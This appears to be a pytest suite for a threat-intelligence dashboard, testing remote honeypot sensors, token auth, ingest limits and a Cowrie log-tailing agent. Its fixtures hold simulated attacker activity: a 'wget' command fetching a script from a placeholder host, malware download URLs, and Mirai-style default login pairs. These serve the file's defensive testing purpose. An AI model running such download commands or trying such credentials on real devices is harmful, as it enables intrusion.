import json
import time

from fastapi.testclient import TestClient
from gti import sensor
from gti.db import MIGRATIONS, Database
from conftest import do_setup

GOOD = [
    {"ip": "45.33.32.156", "category": "ssh_bruteforce"},
    {"ip": "45.33.32.156", "category": "ssh_bruteforce", "port": 2222},
    {"ip": "185.220.101.1", "category": "blocked_connection", "port": 3389, "proto": "TCP"},
]
BAD = [
    {"ip": "192.168.1.5", "category": "ssh_bruteforce"},          # private: ignored
    {"ip": "8.8.8.8", "category": "made_up"},                       # unknown category
    {"ip": "not-an-ip", "category": "ssh_bruteforce"},
    "string", {"category": "ssh_bruteforce"},
]


def test_parse_remote_batch_validates_everything():
    now = int(time.time())
    recs, bad = sensor.parse_remote_batch(GOOD + BAD, now)
    assert len(recs) == 3 and bad == 5
    assert recs[0]["port"] == 2222 or recs[0]["port"] == 22
    assert recs[2] == {"ip": "185.220.101.1", "category": "blocked_connection", "port": 3389, "proto": "tcp", "ts": now, "detail": None}
    # timestamps: far future / far past are clamped to now, sane ones kept
    r, _ = sensor.parse_remote_batch([{"ip": "8.8.8.8", "category": "ssh_bruteforce", "ts": now + 10**6},
                                      {"ip": "8.8.4.4", "category": "ssh_bruteforce", "ts": now - 60}], now)
    assert r[0]["ts"] == now and r[1]["ts"] == now - 60
    assert sensor.parse_remote_batch("nope", now) == ([], 0)
    big, bad = sensor.parse_remote_batch(GOOD * 400, now)
    assert len(big) == sensor.REMOTE_MAX_EVENTS and bad == 1200 - 500


def mk(authed, **kw):
    r = authed.post("/api/sensors", json={"name": "Garage Pi", **kw})
    assert r.status_code == 200, r.text
    return r.json()


def push(client, token, body, **kw):
    return client.post("/api/sensors/ingest", json=body, headers={"authorization": f"Bearer {token}", "x-csrf-token": ""}, **kw)


def test_sensor_lifecycle_and_ingest(authed, app):
    s = mk(authed, lat=51.5, lon=-0.1)
    assert s["status"] == "never" and "." in s["token"] and s["lat"] == 51.5
    listed = authed.get("/api/sensors").json()
    assert [x["id"] for x in listed["sensors"]] == [s["id"]] and "token" not in json.dumps(listed)
    with app.state.db.conn() as c:     # only a hash is stored
        assert s["token"].split(".")[1] not in json.dumps([tuple(r) for r in c.execute("SELECT * FROM sensors")])
    anon = TestClient(app, base_url="http://testserver")     # no cookie: the bearer token alone is the credential
    r = push(anon, s["token"], {"version": "1.6.0", "events": GOOD + BAD})
    assert r.status_code == 200 and r.json()["accepted"] == 3 and r.json()["rejected"] == 5
    d = authed.get("/api/sensors").json()["sensors"][0]
    assert d["status"] == "online" and d["events_total"] == 3 and d["last_version"] == "1.6.0"
    ev = authed.get("/api/events?source=remote_sensors").json()["events"]
    assert ev and all(e["sensor_id"] == s["id"] and e["observation_type"] == "direct_observation" for e in ev)
    assert "one of your sensors" in ev[0]["doing"]
    det = authed.get("/api/ip/185.220.101.1").json()
    assert det["observed"] is True and "remote sensor" in det["activity"][0]["what"]
    src = {x["id"]: x for x in authed.get("/api/sources").json()["sources"]}["remote_sensors"]
    assert src["status"] == "ok" and src["next_run"] is None and src["observation_type"] == "direct_observation"
    # heartbeat (no events) still updates last_seen
    assert push(anon, s["token"], {"events": []}).json()["accepted"] == 0


def test_ingest_auth_and_limits(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    assert push(anon, "nope", {}).status_code == 401
    assert push(anon, s["id"] + ".wrongsecret", {}).status_code == 401
    assert anon.post("/api/sensors/ingest", json={}).status_code == 401
    # other sensor's id with this sensor's secret fails
    other = mk(authed, name="Other")
    assert push(anon, other["id"] + "." + s["token"].split(".")[1], {}).status_code == 401
    # 5 failures lock the client address
    for _ in range(5):
        push(anon, "bad.token", {})
    assert push(anon, s["token"], {"events": []}).status_code == 429


def test_disable_rotate_delete(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    assert push(anon, s["token"], {"events": GOOD}).status_code == 200
    assert authed.put(f"/api/sensors/{s['id']}", json={"enabled": False}).json()["status"] == "disabled"
    assert push(anon, s["token"], {"events": GOOD}).status_code == 403
    authed.put(f"/api/sensors/{s['id']}", json={"enabled": True})
    new = authed.post(f"/api/sensors/{s['id']}/rotate").json()["token"]
    assert new != s["token"] and new.split(".")[0] == s["id"]
    assert push(anon, s["token"], {"events": []}).status_code == 401
    assert push(anon, new, {"events": []}).status_code == 200
    # rename + move + clear location
    u = authed.put(f"/api/sensors/{s['id']}", json={"name": "Renamed", "lat": 1, "lon": 2}).json()
    assert u["name"] == "Renamed" and (u["lat"], u["lon"]) == (1, 2)
    assert authed.put(f"/api/sensors/{s['id']}", json={"lat": None, "lon": None}).json()["lat"] is None
    assert authed.delete(f"/api/sensors/{s['id']}").status_code == 200
    assert push(anon, new, {"events": []}).status_code == 401
    assert authed.delete(f"/api/sensors/{s['id']}").status_code == 404


def test_sensor_input_validation_and_auth_required(authed, app):
    for bad in ({}, {"name": ""}, {"name": "x" * 41}, {"name": "ok", "lat": 91, "lon": 0}, {"name": "ok", "lat": 5},
                {"name": "ok", "lat": True, "lon": 1}):
        assert authed.post("/api/sensors", json=bad).status_code == 422, bad
    anon = TestClient(app, base_url="http://testserver")
    assert anon.get("/api/sensors").status_code == 401
    assert anon.post("/api/sensors", json={"name": "x"}).status_code in (401, 403)
    for i in range(20):
        authed.post("/api/sensors", json={"name": f"s{i}"})
    assert authed.post("/api/sensors", json={"name": "one too many"}).status_code == 409


def test_source_disabled_rejects_ingest(authed, app):
    s = mk(authed)
    authed.put("/api/sources/remote_sensors", json={"enabled": False})
    anon = TestClient(app, base_url="http://testserver")
    assert push(anon, s["token"], {"events": GOOD}).status_code == 409


def test_body_limits(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    h = {"authorization": f"Bearer {s['token']}"}
    assert anon.post("/api/sensors/ingest", content=b"{not json", headers=h).status_code == 400
    assert anon.post("/api/sensors/ingest", content=b"[1,2]", headers=h).status_code == 400
    assert anon.post("/api/sensors/ingest", content=b"x" * 1_000_001, headers=h).status_code == 413


def test_migration_v5_to_v6(tmp_path):
    import sqlite3
    p = str(tmp_path / "old.db")
    con = sqlite3.connect(p)
    con.execute("CREATE TABLE schema_version(v INTEGER NOT NULL)")
    for i, m in enumerate(MIGRATIONS[:5], 1):
        con.executescript(m)
        con.execute("INSERT INTO schema_version(v) VALUES(?)", (i,))
    con.execute("INSERT INTO events(ts,ip,source,category,observation_type) VALUES(1,'8.8.8.8','feodo','botnet_c2','third_party_report')")
    con.commit(); con.close()
    db = Database(p)
    assert db.schema_version() == len(MIGRATIONS) >= 6
    with db.conn() as c:
        assert c.execute("SELECT sensor_id, detail FROM events").fetchone()[:] == (None, None)
        assert c.execute("SELECT COUNT(*) FROM sensors").fetchone()[0] == 0


def _agent():
    import importlib.util, os
    p = os.path.join(os.path.dirname(__file__), "..", "..", "frontend", "gti-sensor-agent.py")
    spec = importlib.util.spec_from_file_location("gti_sensor_agent", p)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def test_agent_parses_exactly_like_the_dashboard_sensor():
    from test_sensor import LINES
    agent = _agent()
    for ident, msg in LINES:
        assert agent.parse_line(ident, msg) == sensor.parse_line(ident, msg), msg
    assert agent.trusted({"_UID": "0"}) and agent.trusted({"_TRANSPORT": "kernel"})
    assert not agent.trusted({"_UID": "1000"}) and not agent.trusted({})


def test_agent_follows_cowrie_log(tmp_path):
    agent = _agent()
    log = tmp_path / "cowrie.json"
    log.write_text(json.dumps({"eventid": "cowrie.login.failed", "src_ip": "45.33.32.156", "username": "old", "password": "x"}) + "\n")
    tail = agent.CowrieTail(str(log))
    assert tail.read() == []                       # first start: existing history is not re-sent
    L = lambda **k: json.dumps(k) + "\n"
    with open(log, "a") as f:
        f.write(L(eventid="cowrie.login.failed", src_ip="45.33.32.156", username="root", password="123456", timestamp="2026-11-30T10:00:00.123456Z"))
        f.write(L(eventid="cowrie.login.success", src_ip="45.33.32.156", username="root", password="hunter2"))
        f.write(L(eventid="cowrie.command.input", src_ip="45.33.32.156", input="wget http://203.0.113.9/x.sh"))
        f.write(L(eventid="cowrie.session.file_download", src_ip="45.33.32.156", url="http://203.0.113.9/x.sh", shasum="ab" * 32))
        f.write(L(eventid="cowrie.session.file_download.failed", src_ip="8.8.8.8", url="http://bad/x"))
        f.write(L(eventid="cowrie.direct-tcpip.request", src_ip="185.220.101.1", dst_ip="93.184.216.34", dst_port=25))
        f.write(L(eventid="cowrie.session.connect", src_ip="8.8.8.8", dst_port=2222))        # bare connection: not reported
        f.write(L(eventid="cowrie.command.input", src_ip="10.0.0.1", input="ls"))             # private source: ignored
        f.write(L(eventid="cowrie.command.input", src_ip="8.8.4.4", input=""))                # nothing typed: ignored
        f.write('{"eventid": "cowrie.login.failed", "src_ip": "8.8.4.4", "username": "a", "password": "b"')   # partial line: wait
    r = tail.read()
    assert [(x["ip"], x["category"], x["detail"]) for x in r] == [
        ("45.33.32.156", "ssh_bruteforce", "root / 123456"),
        ("45.33.32.156", "honeypot_access", "root / hunter2"),
        ("45.33.32.156", "honeypot_command", "wget http://203.0.113.9/x.sh"),
        ("45.33.32.156", "malware_download", "http://203.0.113.9/x.sh sha256:" + "ab" * 32),
        ("8.8.8.8", "malware_download", "http://bad/x (failed)"),
        ("185.220.101.1", "proxy_abuse", "93.184.216.34:25")]
    assert r[0]["ts"] == 1796032800                   # 2026-11-30T10:00:00Z, read as UTC
    with open(log, "a") as f:
        f.write("}\n")
    assert [x["ip"] for x in tail.read()] == ["8.8.4.4"]
    log.write_text("")                              # rotation/truncation: start again from the top
    with open(log, "a") as f:
        f.write(L(eventid="cowrie.login.success", src_ip="1.1.1.1", username="u", password="p"))
    assert [x["ip"] for x in tail.read()] == ["1.1.1.1"]


HP = [
    {"ip": "45.33.32.156", "category": "ssh_bruteforce", "detail": "root / 123456"},
    {"ip": "45.33.32.156", "category": "ssh_bruteforce", "detail": "admin / admin"},
    {"ip": "45.33.32.156", "category": "honeypot_access", "detail": "root / hunter2"},
    {"ip": "45.33.32.156", "category": "honeypot_command", "detail": "uname -a"},
    {"ip": "45.33.32.156", "category": "honeypot_command", "detail": "wget http://203.0.113.9/x.sh"},
    {"ip": "45.33.32.156", "category": "honeypot_command", "detail": "uname -a"},
    {"ip": "45.33.32.156", "category": "malware_download", "detail": "http://203.0.113.9/x.sh sha256:abc123"},
    {"ip": "185.220.101.1", "category": "proxy_abuse", "detail": "93.184.216.34:25"},
]


def test_detail_is_sanitised():
    now = int(time.time())
    evil = "ls\x1b[31m\r\n\x00" + "A" * 500
    r, _ = sensor.parse_remote_batch([{"ip": "8.8.8.8", "category": "honeypot_command", "detail": evil},
                                      {"ip": "8.8.4.4", "category": "honeypot_command", "detail": 123},
                                      {"ip": "1.1.1.1", "category": "honeypot_command", "detail": "   "}], now)
    assert len(r[0]["detail"]) == sensor.DETAIL_MAX and r[0]["detail"].isprintable() and "\x1b" not in r[0]["detail"]
    assert r[1]["detail"] is None and r[2]["detail"] is None


def test_honeypot_events_carry_detail_end_to_end(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    assert push(anon, s["token"], {"events": HP}).json()["accepted"] == 8
    ev = authed.get("/api/events?source=remote_sensors&limit=50").json()["events"]
    by = {}
    for e in ev:
        by.setdefault(e["category"], []).append(e)
    # login attempts of one attacker in one push are merged into a single event with the first credentials
    assert len(by["ssh_bruteforce"]) == 1 and by["ssh_bruteforce"][0]["detail"] == "root / 123456 (+1 more)"
    assert "root / 123456" in by["ssh_bruteforce"][0]["doing"]
    # every distinct command is its own event; an identical repeat is merged with a count
    cmds = {e["detail"] for e in by["honeypot_command"]}
    assert cmds == {"uname -a (x2)", "wget http://203.0.113.9/x.sh"}
    assert by["honeypot_access"][0]["doing"] == "Got in to a honeypot (login accepted): root / hunter2"
    assert by["malware_download"][0]["doing"].startswith("Downloaded to a honeypot: http://203.0.113.9/x.sh")
    assert by["proxy_abuse"][0]["detail"] == "93.184.216.34:25"
    d = authed.get("/api/ip/45.33.32.156").json()
    what = " | ".join(a["what"] for a in d["activity"])
    assert "Ran 3 command(s) inside a honeypot" in what          # 3 commands received (uname twice, wget once)
    assert "Recent: " in what and "wget http://203.0.113.9/x.sh" in what and "root / hunter2" in what
    assert d["observed"] is True
    cats = {i["category"] for i in d["indicators"]}
    assert {"ssh_bruteforce", "honeypot_access", "honeypot_command", "malware_download"} <= cats
    # unknown categories are still rejected
    assert push(anon, s["token"], {"events": [{"ip": "8.8.8.8", "category": "nope"}]}).json()["rejected"] == 1


def test_local_sensor_events_unchanged_by_detail_column(make_app):
    from test_sensor import fake_reader, LINES
    app = make_app(None, journal_reader=fake_reader([LINES]))
    app.state.collector.run_source("local_sensor")
    with app.state.db.conn() as cx:
        assert cx.execute("SELECT COUNT(*) FROM events WHERE detail IS NOT NULL").fetchone()[0] == 0


def test_agent_warns_once_about_a_missing_cowrie_log_and_recovers(tmp_path, capsys):
    # a wrong --cowrie-log path used to be silent: the agent looked healthy but never sent anything
    agent = _agent()
    log = tmp_path / "cowrie.json"
    tail = agent.CowrieTail(str(log))
    assert tail.read() == [] and tail.read() == []
    out = capsys.readouterr().out
    assert out.count("WARNING: Cowrie log") == 1 and "not found" in out       # once, not every cycle
    log.write_text(json.dumps({"eventid": "cowrie.login.failed", "src_ip": "45.33.32.156"}) + "\n")
    assert tail.read() == []                                                     # appears: follow from its end
    out = capsys.readouterr().out
    assert "readable again" in out and "following Cowrie log" in out
    with open(log, "a") as f:
        f.write(json.dumps({"eventid": "cowrie.login.failed", "src_ip": "45.33.32.156"}) + "\n")
    assert [x["ip"] for x in tail.read()] == ["45.33.32.156"]


def test_agent_reports_a_missing_cowrie_folder(tmp_path, capsys):
    agent = _agent()
    agent.CowrieTail(str(tmp_path / "nope" / "cowrie.json")).read()
    assert "folder" in capsys.readouterr().out


def test_agent_counts_private_sources(tmp_path):
    agent = _agent()
    log = tmp_path / "cowrie.json"
    log.write_text("")
    tail = agent.CowrieTail(str(log))
    tail.read()
    with open(log, "a") as f:
        for ip in ("192.168.0.1", "172.17.0.1", "45.33.32.156"):
            f.write(json.dumps({"eventid": "cowrie.login.failed", "src_ip": ip, "username": "a", "password": "b"}) + "\n")
        f.write(json.dumps({"eventid": "cowrie.session.connect", "src_ip": "10.0.0.9"}) + "\n")   # not reported at all
        f.write(json.dumps({"eventid": "cowrie.command.input", "src_ip": "10.0.0.8", "input": ""}) + "\n")   # no content: ignored
    assert [x["ip"] for x in tail.read()] == ["45.33.32.156"]
    assert tail.take_private() == (2, "172.17.0.1")
    assert tail.take_private() == (0, None)


def test_agent_permission_problem_is_reported(tmp_path, capsys):
    import os
    import pytest
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        pytest.skip("root can read anything")
    agent = _agent()
    d = tmp_path / "locked"
    d.mkdir()
    (d / "cowrie.json").write_text("")
    d.chmod(0)
    try:
        agent.CowrieTail(str(d / "cowrie.json")).read()
    finally:
        d.chmod(0o755)
    assert "permission denied" in capsys.readouterr().out


def test_agent_tells_telnet_from_ssh_sessions(tmp_path):
    agent = _agent()
    log = tmp_path / "cowrie.json"
    log.write_text("")
    tail = agent.CowrieTail(str(log))
    tail.read()
    L = lambda **k: json.dumps(k) + "\n"
    with open(log, "a") as f:
        f.write(L(eventid="cowrie.session.connect", session="t1", protocol="telnet", src_ip="45.33.32.156", dst_port=2223))
        f.write(L(eventid="cowrie.session.connect", session="s1", protocol="ssh", src_ip="8.8.8.8", dst_port=2222))
        f.write(L(eventid="cowrie.login.failed", session="t1", src_ip="45.33.32.156", username="root", password="xc3511"))
        f.write(L(eventid="cowrie.login.success", session="t1", src_ip="45.33.32.156", username="root", password="vizxv"))
        f.write(L(eventid="cowrie.command.input", session="t1", src_ip="45.33.32.156", input="busybox MIRAI"))
        f.write(L(eventid="cowrie.login.failed", session="s1", src_ip="8.8.8.8", username="admin", password="admin"))
        f.write(L(eventid="cowrie.login.failed", session="never-seen", src_ip="8.8.4.4", username="a", password="b"))   # started mid-session
        f.write(L(eventid="cowrie.session.closed", session="t1", src_ip="45.33.32.156"))
        f.write(L(eventid="cowrie.login.failed", session="t1", src_ip="45.33.32.156", username="x", password="y"))     # after close: forgotten
    got = [(x["ip"], x["category"], x["port"]) for x in tail.read()]
    assert got == [("45.33.32.156", "telnet_bruteforce", 23), ("45.33.32.156", "honeypot_access", 23),
                   ("45.33.32.156", "honeypot_command", 23), ("8.8.8.8", "ssh_bruteforce", 22),
                   ("8.8.4.4", "ssh_bruteforce", 22), ("45.33.32.156", "ssh_bruteforce", 22)]
    assert "s1" in tail.sessions and "t1" not in tail.sessions
    for i in range(20005):                      # the session table is bounded
        tail.sessions[f"x{i}"] = "ssh"
    with open(log, "a") as f:
        f.write(L(eventid="cowrie.session.connect", session="new", protocol="telnet", src_ip="1.1.1.1"))
    tail.read()
    assert len(tail.sessions) <= 20001


def test_telnet_events_show_as_telnet(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    ev = [{"ip": "45.33.32.156", "category": "telnet_bruteforce", "detail": "root / xc3511", "port": 23},
          {"ip": "45.33.32.156", "category": "honeypot_access", "detail": "root / vizxv", "port": 23},
          {"ip": "8.8.8.8", "category": "telnet_bruteforce"}]                       # port omitted: defaults to 23
    assert push(anon, s["token"], {"events": ev}).json()["accepted"] == 3
    rows = authed.get("/api/events?source=remote_sensors&limit=20").json()["events"]
    by = {(e["ip"], e["category"]): e for e in rows}
    assert by[("8.8.8.8", "telnet_bruteforce")]["port"] == 23
    assert by[("45.33.32.156", "telnet_bruteforce")]["doing"] == "Telnet password guessing against a honeypot (root / xc3511)"
    assert by[("45.33.32.156", "honeypot_access")]["doing"] == "Got in to a honeypot via Telnet (login accepted): root / vizxv"
    what = " | ".join(a["what"] for a in authed.get("/api/ip/45.33.32.156").json()["activity"])
    assert "over Telnet" in what and "Mirai" in what


def test_scores_reflect_what_the_sensor_saw(authed, app):
    s = mk(authed)
    anon = TestClient(app, base_url="http://testserver")
    ev = [{"ip": "8.8.8.8", "category": "blocked_connection", "port": 445},             # one blocked packet: spoofable
          {"ip": "8.8.4.4", "category": "malware_download", "detail": "http://203.0.113.9/x"},
          {"ip": "1.1.1.1", "category": "ssh_bruteforce"}] + [{"ip": "9.9.9.9", "category": "ssh_bruteforce"}] * 8
    assert push(anon, s["token"], {"events": ev}).json()["accepted"] == 11
    score = lambda ip: authed.get(f"/api/ip/{ip}").json()["score"]
    assert score("8.8.8.8")["score"] == 40
    assert score("8.8.4.4")["score"] == 95 and score("8.8.4.4")["breakdown"][0]["category"] == "malware_download"
    assert score("1.1.1.1")["score"] == 60
    assert score("9.9.9.9")["score"] == 75 and score("9.9.9.9")["breakdown"][0]["bonus"] == 15   # 8 attempts: +15
    pts = {p["ip"]: p["score"] for p in authed.get("/api/map").json()["points"]}
    assert pts["8.8.4.4"] == 95 and pts["9.9.9.9"] == 75                                          # the map uses the same numbers


def test_overlapping_blocklists_do_not_pose_as_three_confirmations(make_app):
    app = make_app(lambda fid, key: "8.8.8.8\n")
    for fid in ("blocklist_de", "cins", "et_compromised"):
        app.state.collector.run_source(fid)
    with TestClient(app, base_url="http://testserver") as cl:
        do_setup(cl, app)
        sc = cl.get("/api/ip/8.8.8.8").json()["score"]
        assert sc["score"] == 70 and sc["confidence"] == "low" and sc["independent"] == 1
        assert {b["counted_at"] for b in sc["breakdown"]} == {"full", "25%"}
